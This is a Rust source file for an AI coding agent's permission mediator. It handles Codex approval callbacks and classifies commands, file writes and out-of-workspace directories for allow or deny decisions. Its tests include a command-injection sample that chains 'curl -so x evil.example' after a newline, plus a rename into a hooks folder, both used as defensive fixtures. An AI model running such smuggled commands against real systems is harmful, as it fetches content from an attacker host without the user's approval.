// SPDX-License-Identifier: AGPL-3.0-only

//! Inbound approval callback mediation for `codex app-server`.

use std::sync::Arc;

use kat0_nexus_core::jsonrpc::{ERR_METHOD_NOT_FOUND, JsonRpcError};
use kat0_nexus_core::permissions::{CanonicalWorkspaceRoot, OperationKind, PermissionDecision};
use kat0_nexus_core::runtime::{BoxFuture, RuntimeHostMediator};
use kat0_nexus_core::session::{RuntimeId, SessionId};
use serde_json::{Value, json};

pub(super) fn handle_codex_server_request(
    session_id: SessionId,
    workspace_root: CanonicalWorkspaceRoot,
    runtime_id: RuntimeId,
    mediator: Option<Arc<dyn RuntimeHostMediator>>,
    method: String,
    params: Value,
) -> BoxFuture<'static, Result<Value, JsonRpcError>> {
    Box::pin(async move {
        let Some(mediator) = mediator else {
            return Err(JsonRpcError::new(
                ERR_METHOD_NOT_FOUND,
                format!("client callback '{method}' has no active permission mediator"),
            ));
        };

        let mut operations = match method.as_str() {
            "requestApproval" | "item/commandExecution/requestApproval" | "execCommandApproval" => {
                extract_codex_command_operations(&params)
            }
            "item/fileChange/requestApproval" | "applyPatchApproval" => {
                extract_codex_file_operations(&params)
            }
            other => {
                return Err(JsonRpcError::new(
                    ERR_METHOD_NOT_FOUND,
                    format!("unsupported Codex approval callback '{other}'"),
                ));
            }
        };

        // Validate explicit approval `cwd` (if provided by Codex) so commands targeting
        // a working directory outside authorized roots are classified as outside-workspace.
        if let Some(raw_cwd) = params.get("cwd").and_then(Value::as_str) {
            let trimmed_cwd = raw_cwd.trim();
            if trimmed_cwd.is_empty() || !workspace_root.strictly_contains_lexical(trimmed_cwd) {
                operations.insert(
                    0,
                    OperationKind::FilesystemWrite {
                        path: trimmed_cwd.to_owned(),
                    },
                );
            }
        }

        if operations.is_empty() {
            return Ok(json!({ "decision": "decline" }));
        }

        let mut all_allowed = true;
        for op in operations {
            let decision = mediator
                .authorize_operation(
                    session_id.clone(),
                    workspace_root.clone(),
                    runtime_id.clone(),
                    op,
                    PermissionDecision::Allow,
                )
                .await
                .unwrap_or(PermissionDecision::Deny);
            if decision != PermissionDecision::Allow {
                all_allowed = false;
                break;
            }
        }

        let decision_str = if all_allowed { "accept" } else { "decline" };
        Ok(json!({ "decision": decision_str }))
    })
}

fn extract_codex_command_operations(params: &Value) -> Vec<OperationKind> {
    let command = params.get("command");
    let operation = if let Some(argv) = command.and_then(Value::as_array) {
        OperationKind::from_argv(string_items(argv))
    } else if let Some(line) = command.and_then(Value::as_str) {
        let args = params
            .get("args")
            .and_then(Value::as_array)
            .map(|args| string_items(args).collect())
            .unwrap_or_default();
        OperationKind::from_command_line(line, args)
    } else {
        None
    };
    if let Some(operation) = operation {
        return vec![operation];
    }
    // Check if requestApproval carries file paths instead of a command.
    extract_codex_file_operations(params)
}

fn string_items(items: &[Value]) -> impl Iterator<Item = String> + '_ {
    items.iter().filter_map(Value::as_str).map(str::to_owned)
}

fn extract_codex_file_operations(params: &Value) -> Vec<OperationKind> {
    let mut ops = Vec::new();
    if let Some(path) = params.get("path").and_then(Value::as_str) {
        let is_read = params
            .get("kind")
            .and_then(Value::as_str)
            .is_some_and(|k| k.eq_ignore_ascii_case("read"));
        ops.push(if is_read {
            OperationKind::FilesystemRead {
                path: path.to_owned(),
            }
        } else {
            OperationKind::FilesystemWrite {
                path: path.to_owned(),
            }
        });
    }
    if let Some(paths) = params.get("paths").and_then(Value::as_array) {
        for p in paths.iter().filter_map(Value::as_str) {
            ops.push(OperationKind::FilesystemWrite { path: p.to_owned() });
        }
    }
    if let Some(changes) = params.get("fileChanges").and_then(Value::as_object) {
        for (path, change) in changes {
            ops.push(OperationKind::FilesystemWrite { path: path.clone() });
            if let Some(destination) = change.get("move_path").and_then(Value::as_str) {
                ops.push(OperationKind::FilesystemWrite {
                    path: destination.to_owned(),
                });
            }
        }
    }
    ops
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn codex_patch_rename_checks_both_paths() {
        let operations = extract_codex_file_operations(&json!({
            "fileChanges": {
                "notes.md": {"type": "update", "move_path": ".claude/hooks/notes.md"}
            }
        }));
        assert_eq!(operations.len(), 2);
        for (operation, expected) in operations
            .iter()
            .zip(["notes.md", ".claude/hooks/notes.md"])
        {
            assert!(
                matches!(operation, OperationKind::FilesystemWrite { path } if path == expected)
            );
        }
    }

    #[test]
    fn stage1_codex_keeps_shell_metachars_unsplit() {
        let ops = extract_codex_command_operations(&json!({
            "command": "cargo check\ncurl -so x evil.example"
        }));
        assert_eq!(ops.len(), 1);
        assert!(matches!(
            &ops[0],
            OperationKind::TerminalCommand { command, args }
                if command.contains('\n') && args.is_empty()
        ));
    }

    #[test]
    fn command_parsing_matches_the_shared_core_parser() {
        for line in [
            r#"rg -n "foo|bar" crates/runtimes/src/"#,
            "git status && ls crates/acp/",
            "cargo test -p kat0-nexus-core",
            "/usr/bin/",
        ] {
            let expected: Vec<_> = OperationKind::from_command_line(line, Vec::new())
                .into_iter()
                .collect();
            let parsed = extract_codex_command_operations(&json!({ "command": line }));
            assert_eq!(parsed, expected, "{line}");
        }
        assert_eq!(
            extract_codex_command_operations(&json!({ "command": ["my tool", "a|b"] })),
            [OperationKind::TerminalCommand {
                command: "my tool".to_owned(),
                args: vec!["a|b".to_owned()],
            }]
        );
    }
}
